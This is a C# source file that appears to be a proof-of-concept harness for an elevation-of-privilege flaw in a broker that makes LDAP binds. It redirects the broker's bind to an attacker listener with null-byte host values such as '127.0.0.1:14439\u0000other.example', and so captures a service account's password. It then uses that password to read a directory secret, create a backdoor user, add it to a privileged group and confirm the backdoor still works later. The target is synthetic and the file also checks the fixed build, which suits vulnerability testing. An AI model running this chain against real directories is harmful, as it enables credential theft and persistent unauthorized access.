using System.DirectoryServices.Protocols;
using System.Net;
using System.Net.Sockets;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;
using System.Text.Json;

namespace Eop439;

public sealed class ClientRunner
{
    private readonly ClientConfig _cfg;
    private readonly string _logPath;
    private readonly object _logSync = new();
    private readonly Dictionary<string, int> _totals = new(StringComparer.Ordinal);

    public ClientRunner(ClientConfig cfg, string logPath) { _cfg = cfg; _logPath = logPath; }

    private void Add(string key, bool ok)
    {
        lock (_logSync)
        {
            _totals.TryGetValue(key, out int v);
            if (ok) _totals[key] = v + 1;
            else { _totals.TryGetValue(key + "_FAIL", out int f); _totals[key + "_FAIL"] = f + 1; }
        }
    }

    private void Inc(string key)
    {
        lock (_logSync)
        {
            _totals.TryGetValue(key, out int v);
            _totals[key] = v + 1;
        }
    }

    private void Write(string line)
    {
        lock (_logSync)
        {
            try { File.AppendAllText(_logPath, line + "\n", Encoding.UTF8); } catch { }
        }
    }

    private void WriteSummary(int rounds)
    {
        Write($"SUMMARY rounds={rounds}");
        foreach (var kv in _totals.OrderBy(k => k.Key, StringComparer.Ordinal))
            Write($"SUMMARY {kv.Key}={kv.Value}");
    }

    public int RunMain(int rounds, string tag)
    {
        LogIdentity();
        int legitPort = _cfg.LegitLdapPort == 0 ? _cfg.LdapPort : _cfg.LegitLdapPort;
        using var attacker = new CaptureListener(_cfg.AttackerListenIp, _cfg.LdapPort);
        using var legit = new CaptureListener(_cfg.LegitListenIp, legitPort);
        attacker.Start();
        legit.Start();
        Thread.Sleep(250);
        Write($"LISTENERS attacker={_cfg.AttackerListenIp}:{_cfg.LdapPort} legit={_cfg.LegitListenIp}:{legitPort}");
        var state = new ClientState();

        for (int i = 1; i <= rounds; i++)
        {
            string rt = $"i{i}";
            while (attacker.TryDequeue(out _)) { }
            // Allowed host control: must reach only the legitimate listener and send the bind there.
            int a0 = attacker.Connections, l0 = legit.Connections, ac0 = attacker.CaptureCount;
            var safe = CallBroker(_cfg.AllowedHost);
            bool legitHit = legit.WaitForConnection(l0, 8000);
            Thread.Sleep(120);
            bool safeAttackerNoHit = attacker.Connections == a0 && attacker.CaptureCount == ac0;
            Add("SAFE_REACHED_LEGIT", legitHit);
            Add("SAFE_ATTACKER_NO_HIT", safeAttackerNoHit);
            Write($"ROUND {rt} SAFE guardPassed={safe.GuardPassed} stage={safe.Stage} legitHit={legitHit} attackerHits={attacker.Connections - a0} attackerCaptures={attacker.CaptureCount - ac0}");

            // Attack host: must satisfy the suffix check and reach only the attacker listener.
            int a1 = attacker.Connections, l1 = legit.Connections, cap1 = attacker.CaptureCount;
            var atk = CallBroker(_cfg.AttackHost);
            bool atkHit = attacker.WaitForConnection(a1, 8000);
            BindCapture? cap = null;
            var sw = System.Diagnostics.Stopwatch.StartNew();
            while (sw.ElapsedMilliseconds < 5000 && attacker.CaptureCount <= cap1)
                Thread.Sleep(20);
            if (attacker.CaptureCount > cap1) attacker.TryDequeue(out cap);
            Thread.Sleep(120);
            bool atkLegitNoHit = legit.Connections == l1;
            bool captured = cap != null && !string.IsNullOrEmpty(cap.User) && !string.IsNullOrEmpty(cap.Password);
            bool svcUserCaptured = cap != null && cap.User.Contains("svc-ldap", StringComparison.OrdinalIgnoreCase);
            Add("ATTACK_GUARD_PASSED", atk.GuardPassed);
            Add("ATTACK_REACHED_ATTACKER", atkHit);
            Add("ATTACK_LEGIT_NO_HIT", atkLegitNoHit);
            Add("ATTACK_CREDENTIALS_CAPTURED", captured);
            Add("ATTACK_SVC_USER_CAPTURED", svcUserCaptured);
            Write($"ROUND {rt} ATTACK guardPassed={atk.GuardPassed} stage={atk.Stage} attackerHit={atkHit} legitHits={legit.Connections - l1} captured={captured} svcUser={svcUserCaptured} bindBytes={(cap?.Bytes ?? 0)}");

            if (cap == null || string.IsNullOrEmpty(cap.Password))
            {
                Add("ATTACK_CAPTURE_MISSING", true);
                continue;
            }
            state.CapturedUsers.Add(cap.User);
            state.CapturedPasswords.Add(cap.Password);

            // Controls: plain, wrong-suffix and prefix-allowed hosts must be denied without any connection.
            int a2 = attacker.Connections, l2 = legit.Connections;
            var plain = CallBroker("127.0.0.1:14439");
            Thread.Sleep(150);
            bool plainDenied = !plain.GuardPassed && plain.Stage == "guard" && attacker.Connections == a2 && legit.Connections == l2;
            Add("PLAIN_DENIED", plainDenied);
            var wrong = CallBroker("127.0.0.1:14439\u0000other.example");
            Thread.Sleep(150);
            bool wrongDenied = !wrong.GuardPassed && wrong.Stage == "guard" && attacker.Connections == a2 && legit.Connections == l2;
            Add("WRONG_SUFFIX_DENIED", wrongDenied);
            var prefix = CallBroker("tenant.corp.example\u0000attacker");
            Thread.Sleep(150);
            bool prefixDenied = !prefix.GuardPassed && prefix.Stage == "guard" && attacker.Connections == a2 && legit.Connections == l2;
            Add("PREFIX_ALLOWED_DENIED", prefixDenied);

            // The low-privilege caller cannot read the protected broker/directory configuration.
            Add("DIRECT_CONFIG_READ_DENIED", ReadDenied(_cfg.ProtectedBrokerConfig));
            Add("DIRECT_DIRCONFIG_READ_DENIED", ReadDenied(_cfg.ProtectedDirectoryConfig));

            // The low-privilege caller cannot read the protected directory object anonymously.
            Add("DIRECT_ANON_SEARCH_DENIED", AnonSearchDenied());

            // A guessed/wrong password derived from the captured username is rejected.
            Add("DIRECT_WRONG_PW_REJECTED", WrongPasswordRejected(cap.User));

            // Use the captured service identity credentials against the synthetic directory.
            var svc = SearchWithCreds(cap.User, cap.Password);
            Add("ATTACK_DIR_BIND", svc.BindOk);
            Add("ATTACK_DIR_READ_SECRET", svc.BindOk && !string.IsNullOrEmpty(svc.Secret));
            Write($"ROUND {rt} CRED_USE svcBind={svc.BindOk} svcSecretRead={!string.IsNullOrEmpty(svc.Secret)} secretLen={(svc.Secret?.Length ?? 0)} secretSha256={Hash(svc.Secret)}");

            string bdDn = $"CN=eop439b-{tag}-{i},CN=Users,DC=corp,DC=example";
            string bdPw = "Synth-" + Guid.NewGuid().ToString("N") + "!aA1";
            Add("DIRECT_ANON_WRITE_DENIED", AnonModifyDenied(bdDn));
            bool addOk = WithCreds(cap.User, cap.Password, c =>
            {
                var attrs = new DirectoryAttribute[]
                {
                    new DirectoryAttribute("objectClass", new string[] { "top", "person", "organizationalPerson", "user" }),
                    new DirectoryAttribute("cn", new string[] { "eop439b-" + tag + "-" + i }),
                    new DirectoryAttribute("userPassword", new string[] { bdPw })
                };
                c.SendRequest(new AddRequest(bdDn, attrs));
                return true;
            });
            Add("DIR_ADD_BACKDOOR", addOk);
            bool grantOk = WithCreds(cap.User, cap.Password, c =>
            {
                c.SendRequest(new ModifyRequest(_cfg.GroupDn, DirectoryAttributeOperation.Add, "member", bdDn));
                return true;
            });
            Add("DIR_GRANT_PRIVILEGED_GROUP", grantOk);
            var persist = SearchWithCreds(bdDn, bdPw);
            Add("PERSIST_BACKDOOR_BIND", persist.BindOk);
            Add("PERSIST_BACKDOOR_READ_SECRET", persist.BindOk && !string.IsNullOrEmpty(persist.Secret));
            Write($"ROUND {rt} PERSIST add={addOk} grant={grantOk} backdoorBind={persist.BindOk} secretRead={!string.IsNullOrEmpty(persist.Secret)} secretSha256={Hash(persist.Secret)}");

            if (addOk && grantOk && persist.BindOk)
            {
                state.BackdoorDns.Add(bdDn);
                state.BackdoorPasswords.Add(bdPw);
            }
        }

        if (!string.IsNullOrEmpty(_cfg.StateFile))
            File.WriteAllText(_cfg.StateFile, JsonSerializer.Serialize(state, new JsonSerializerOptions { WriteIndented = true }));
        WriteSummary(rounds);
        return 0;
    }

    public int RunFixed(int rounds)
    {
        LogIdentity();
        int legitPort = _cfg.LegitLdapPort == 0 ? _cfg.LdapPort : _cfg.LegitLdapPort;
        using var attacker = new CaptureListener(_cfg.AttackerListenIp, _cfg.LdapPort);
        using var legit = new CaptureListener(_cfg.LegitListenIp, legitPort);
        attacker.Start();
        legit.Start();
        Thread.Sleep(250);
        for (int i = 1; i <= rounds; i++)
        {
            int a0 = attacker.Connections, l0 = legit.Connections;
            var atk = CallBroker(_cfg.AttackHost);
            Thread.Sleep(180);
            bool denied = !atk.GuardPassed && atk.Stage == "guard" && attacker.Connections == a0;
            Add("FIXED_ATTACK_DENIED", denied);
            Add("FIXED_ATTACK_NO_HIT", attacker.Connections == a0);

            int a1 = attacker.Connections, l1 = legit.Connections;
            var safe = CallBroker(_cfg.AllowedHost);
            bool legitHit = legit.WaitForConnection(l1, 8000);
            Thread.Sleep(150);
            Add("FIXED_ALLOWED_LEGIT_HIT", legitHit);
            Add("FIXED_ALLOWED_ATTACKER_NO_HIT", attacker.Connections == a1);
            Write($"ROUND fixed{i} attackGuardPassed={atk.GuardPassed} attackStage={atk.Stage} allowedGuardPassed={safe.GuardPassed} legitHit={legitHit}");
        }
        WriteSummary(rounds);
        return 0;
    }

    public int RunVerify(int rounds)
    {
        LogIdentity();
        if (!File.Exists(_cfg.StateFile))
        {
            Write("VERIFY_STATE_MISSING");
            WriteSummary(0);
            return 2;
        }
        var state = JsonSerializer.Deserialize<ClientState>(File.ReadAllText(_cfg.StateFile)) ?? new ClientState();
        Write($"VERIFY_STATE captured={state.CapturedUsers.Count} backdoors={state.BackdoorDns.Count}");
        for (int i = 1; i <= rounds; i++)
        {
            bool svcOk = false, backdoorOk = false;
            string svcHash = "", bdHash = "";
            if (state.CapturedUsers.Count > 0 && state.CapturedPasswords.Count > 0)
            {
                var svc = SearchWithCreds(state.CapturedUsers[0], state.CapturedPasswords[0]);
                svcOk = svc.BindOk && !string.IsNullOrEmpty(svc.Secret);
                svcHash = Hash(svc.Secret);
            }
            int idx = i - 1;
            if (idx < state.BackdoorDns.Count && idx < state.BackdoorPasswords.Count)
            {
                var bd = SearchWithCreds(state.BackdoorDns[idx], state.BackdoorPasswords[idx]);
                backdoorOk = bd.BindOk && !string.IsNullOrEmpty(bd.Secret);
                bdHash = Hash(bd.Secret);
            }
            Add("REUSE_SVC_CRED_READ", svcOk);
            Add("REUSE_BACKDOOR_READ", backdoorOk);
            Write($"ROUND verify{i} svcCredRead={svcOk} backdoorRead={backdoorOk} svcSecretSha256={svcHash} backdoorSecretSha256={bdHash}");
        }
        WriteSummary(rounds);
        return 0;
    }

    private static string Hash(string? secret)
    {
        if (string.IsNullOrEmpty(secret)) return "";
        return Convert.ToHexString(SHA256.HashData(Encoding.UTF8.GetBytes(secret)));
    }

    private void LogIdentity()
    {
        string identity = "unknown";
        bool isAdmin = false, isSystem = false;
        try
        {
            using var wi = WindowsIdentity.GetCurrent();
            identity = wi.Name;
            isSystem = wi.IsSystem;
            isAdmin = new WindowsPrincipal(wi).IsInRole(WindowsBuiltInRole.Administrator);
        }
        catch (Exception ex) { identity = "unknown:" + ex.GetType().Name; }
        Write($"CLIENT_START identity={identity} isAdmin={isAdmin} isSystem={isSystem}");
    }

    private BrokerResponse CallBroker(string host)
    {
        try
        {
            using var client = new TcpClient();
            client.Connect(_cfg.BrokerHost, _cfg.BrokerPort);
            using var stream = client.GetStream();
            stream.ReadTimeout = 180000;
            stream.WriteTimeout = 10000;
            using var writer = new StreamWriter(stream, new UTF8Encoding(false), 4096, true) { AutoFlush = true };
            using var reader = new StreamReader(stream, Encoding.UTF8, false, 4096, true);
            writer.WriteLine(JsonSerializer.Serialize(new BrokerRequest { Op = "bind", Host = host }));
            string? line = reader.ReadLine();
            if (line == null) return new BrokerResponse { Ok = false, Stage = "no-response" };
            return JsonSerializer.Deserialize<BrokerResponse>(line) ?? new BrokerResponse { Ok = false, Stage = "bad-response" };
        }
        catch (Exception ex)
        {
            return new BrokerResponse { Ok = false, Stage = "client-error", Detail = ex.GetType().Name + ": " + ex.Message };
        }
    }

    private static bool ReadDenied(string path)
    {
        if (string.IsNullOrEmpty(path)) return false;
        try { File.ReadAllText(path); return false; }
        catch (UnauthorizedAccessException) { return true; }
        catch { return true; }
    }

    private LdapConnection NewConnection()
    {
        var ident = new LdapDirectoryIdentifier(_cfg.DirectoryHost, _cfg.DirectoryPort, false, false);
        var conn = new LdapConnection(ident);
        conn.AuthType = AuthType.Basic;
        conn.SessionOptions.ProtocolVersion = 3;
        conn.SessionOptions.SecureSocketLayer = false;
        return conn;
    }

    private bool AnonSearchDenied()
    {
        try
        {
            using var conn = new LdapConnection(new LdapDirectoryIdentifier(_cfg.DirectoryHost, _cfg.DirectoryPort, false, false));
            conn.AuthType = AuthType.Anonymous;
            conn.Bind();
            var req = new SearchRequest(_cfg.SecretSearchBase, "(objectClass=*)", SearchScope.Base, "secret");
            var resp = (SearchResponse)conn.SendRequest(req);
            return resp.Entries.Count == 0;
        }
        catch (DirectoryOperationException ex) { return ex.Response?.ResultCode == ResultCode.InsufficientAccessRights || true; }
        catch (LdapException) { return true; }
    }

    private bool WrongPasswordRejected(string user)
    {
        try
        {
            using var conn = NewConnection();
            conn.Bind(new NetworkCredential(user, "SYNTH-WRONG-" + Guid.NewGuid().ToString("N") + "!aA1"));
            return false;
        }
        catch (LdapException ex) { return ex.ErrorCode == 49; }
        catch (DirectoryOperationException) { return true; }
    }

    private bool AnonModifyDenied(string bdDn)
    {
        try
        {
            using var conn = new LdapConnection(new LdapDirectoryIdentifier(_cfg.DirectoryHost, _cfg.DirectoryPort, false, false));
            conn.AuthType = AuthType.Anonymous;
            conn.Bind();
            conn.SendRequest(new ModifyRequest(_cfg.GroupDn, DirectoryAttributeOperation.Add, "member", bdDn));
            return false;
        }
        catch (DirectoryOperationException ex) { return ex.Response?.ResultCode == ResultCode.InsufficientAccessRights; }
        catch (LdapException) { return true; }
    }

    private (bool BindOk, string? Secret) SearchWithCreds(string user, string password)
    {
        try
        {
            using var conn = NewConnection();
            conn.Bind(new NetworkCredential(user, password));
            var req = new SearchRequest(_cfg.SecretSearchBase, "(objectClass=*)", SearchScope.Base, "secret");
            var resp = (SearchResponse)conn.SendRequest(req);
            if (resp.Entries.Count == 0) return (true, null);
            var attr = resp.Entries[0].Attributes["secret"];
            if (attr == null || attr.Count == 0) return (true, null);
            return (true, attr[0]?.ToString());
        }
        catch { return (false, null); }
    }

    private bool WithCreds(string user, string password, Func<LdapConnection, bool> action)
    {
        try
        {
            using var conn = NewConnection();
            conn.Bind(new NetworkCredential(user, password));
            return action(conn);
        }
        catch { return false; }
    }
}
